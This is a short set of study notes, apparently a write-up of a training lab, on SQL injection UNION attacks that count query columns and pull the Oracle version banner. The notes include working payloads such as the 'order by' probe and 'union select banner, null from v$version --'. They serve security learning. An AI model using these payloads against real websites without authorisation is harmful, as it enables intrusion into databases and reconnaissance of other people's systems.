- SQL injection UNION attack, determining the number of columns returned by the query
- SQL injection attack, querying the database type and version on Oracle

> ### QUESTION:   
> - This lab contains a SQL injection vulnerability in the `product category` filter. You can 
> use a `UNION attack` to retrieve the results from an injected query.
>
>- To solve the lab, display the `database version string`.


> ### UNDERSTANDING:  
>  - Does databases store their version? `yes`
>  - is it possible to get database's version using a command inside the database? `yes`
>     - Oracle `SELECT BANNER FROM v$version;`
>     - MySql `SELECT VERSION();`
>     - PostgreSQL `SELECT version()`
>     - microsoft SQL server `SELECT @@VERSION;`


- identify the database (oracle)

> - the sql occuring inside the url, not exact
> ```sql
> SELECT all
> FROM products
> WHERE category = 'Food & Drink';
> ```

> - need to find out the number of columns 
> - because for union the rule is both statements must have the same number of columns 
> 
>     - ' order by 2 -- [ increment the number to find the exact number]
>     - ' union select null, null from dual-- [oracle]


> - union select null, null from v$version --
>   - this returns null value from 2 columns, 
>   - but we want the version to be returned
> - union select banner, null from v$version -- (oracle)
> - union select version(), null -- (mysql)
> - cant select any one column because we are using union

> - solve
> ```sql
> select name, description
> from products
> where category = 'Food & Drink' 
> union 
> select banner, null
> from v$version --
> ```

- works on columns with strings
